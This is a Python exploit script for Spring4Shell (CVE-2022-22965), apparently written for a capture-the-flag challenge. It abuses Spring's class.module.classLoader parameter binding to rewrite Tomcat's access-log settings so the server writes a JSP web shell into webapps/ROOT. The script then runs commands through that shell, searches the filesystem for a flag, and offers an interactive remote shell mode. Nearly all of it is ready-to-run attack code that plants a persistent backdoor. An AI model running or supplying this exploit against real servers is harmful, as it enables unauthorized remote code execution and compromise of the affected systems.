#!/usr/bin/env python3
import requests
import sys
import time
from urllib.parse import quote

def exploit_spring4shell(url):
    """Exploit Spring4Shell modificando la configuración de logs de Tomcat"""
    
    print(f"[*] Explotando Spring4Shell en: {url}")
    
    # Paso 1: Configurar el patrón de log para escribir nuestro JSP
    print("[*] Paso 1: Configurando el patrón de log...")
    
    # Headers que contienen partes del payload JSP
    headers = {
        "prefix": "<%",
        "suffix": "%>//",
        "c": "Runtime",
    }
    
    # El patrón que se escribirá en el archivo de log (que será un JSP)
    log_pattern = """<%@ page import="java.util.*,java.io.*"%>
<%
if (request.getParameter("pwd") != null) {
    out.println("<pre>");
    Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
    OutputStream os = p.getOutputStream();
    InputStream in = p.getInputStream();
    DataInputStream dis = new DataInputStream(in);
    String disr = dis.readLine();
    while ( disr != null ) {
        out.println(disr);
        disr = dis.readLine();
    }
    out.println("</pre>");
}
%>"""
    
    # Configurar los parámetros para modificar el AccessLogValve
    params = {
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern": log_pattern,
        "class.module.classLoader.resources.context.parent.pipeline.first.suffix": ".jsp",
        "class.module.classLoader.resources.context.parent.pipeline.first.directory": "webapps/ROOT",
        "class.module.classLoader.resources.context.parent.pipeline.first.prefix": "tomcatwar",
        "class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat": ""
    }
    
    try:
        # Enviar la solicitud GET con los parámetros
        response = requests.get(url, params=params, headers=headers, timeout=10)
        print(f"[+] Solicitud enviada. Status: {response.status_code}")
        
        # Esperar un momento para que se escriba el archivo
        time.sleep(2)
        
        # Paso 2: Verificar si el shell fue creado
        shell_url = url.rstrip('/') + "/tomcatwar.jsp"
        print(f"\n[*] Paso 2: Verificando shell en: {shell_url}")
        
        test_response = requests.get(shell_url, timeout=5)
        if test_response.status_code == 200:
            print(f"[+] ¡Shell creado exitosamente!")
            
            # Probar ejecución de comando
            cmd_url = shell_url + "?pwd=1&cmd=id"
            cmd_response = requests.get(cmd_url, timeout=5)
            if "<pre>" in cmd_response.text and "uid=" in cmd_response.text:
                print(f"[+] ¡RCE confirmado!")
                print(f"[+] Output del comando 'id':")
                print(cmd_response.text)
                return shell_url
            else:
                print("[-] El shell existe pero no ejecuta comandos correctamente")
        else:
            print(f"[-] Shell no accesible. Status: {test_response.status_code}")
            
    except Exception as e:
        print(f"[-] Error: {e}")
    
    return None

def buscar_flag(shell_url):
    """Busca la flag en el sistema"""
    print("\n[*] Buscando la flag...")
    
    comandos = [
        "pwd",
        "ls -la",
        "ls -la /",
        "find / -name flag.txt 2>/dev/null",
        "find / -name '*flag*' -type f 2>/dev/null | head -10",
        "cat /flag.txt",
        "cat /root/flag.txt",
        "cat /home/*/flag.txt",
        "grep -r 'Spring4Shell' / 2>/dev/null | head -5"
    ]
    
    for cmd in comandos:
        print(f"\n[*] Ejecutando: {cmd}")
        try:
            response = requests.get(shell_url + f"?pwd=1&cmd={quote(cmd)}", timeout=10)
            if response.status_code == 200 and "<pre>" in response.text:
                # Extraer el contenido entre <pre> y </pre>
                start = response.text.find("<pre>") + 5
                end = response.text.find("</pre>")
                if start > 4 and end > start:
                    output = response.text[start:end].strip()
                    print(output)
                    
                    # Verificar si encontramos la flag
                    if "Spring4Shell{" in output or "flag{" in output:
                        print(f"\n[+] ¡FLAG ENCONTRADA!")
                        return True
        except Exception as e:
            print(f"[-] Error ejecutando comando: {e}")
    
    return False

def shell_interactivo(shell_url):
    """Shell interactivo"""
    print("\n[+] Entrando en modo shell interactivo. Escribe 'exit' para salir.")
    
    while True:
        try:
            cmd = input("\n$ ")
            if cmd.lower() == 'exit':
                break
            
            response = requests.get(shell_url + f"?pwd=1&cmd={quote(cmd)}", timeout=10)
            if response.status_code == 200 and "<pre>" in response.text:
                start = response.text.find("<pre>") + 5
                end = response.text.find("</pre>")
                if start > 4 and end > start:
                    output = response.text[start:end].strip()
                    print(output)
            else:
                print("[-] Error ejecutando comando")
                
        except KeyboardInterrupt:
            print("\n[*] Saliendo...")
            break
        except Exception as e:
            print(f"[-] Error: {e}")

def main():
    if len(sys.argv) < 2:
        print(f"Uso: {sys.argv[0]} <URL> [-i para shell interactivo]")
        sys.exit(1)
    
    url = sys.argv[1]
    interactive = len(sys.argv) > 2 and sys.argv[2] == '-i'
    
    print("=" * 60)
    print("Spring4Shell RCE Exploit - CVE-2022-22965")
    print("=" * 60)
    
    # Ejecutar el exploit
    shell_url = exploit_spring4shell(url)
    
    if shell_url:
        print(f"\n[+] Exploit exitoso!")
        print(f"[+] Shell disponible en: {shell_url}?pwd=1&cmd=<comando>")
        
        # Buscar la flag
        if not interactive:
            buscar_flag(shell_url)
        else:
            shell_interactivo(shell_url)
    else:
        print("\n[-] El exploit falló. El servidor puede no ser vulnerable o estar parcheado.")

if __name__ == "__main__":
    main()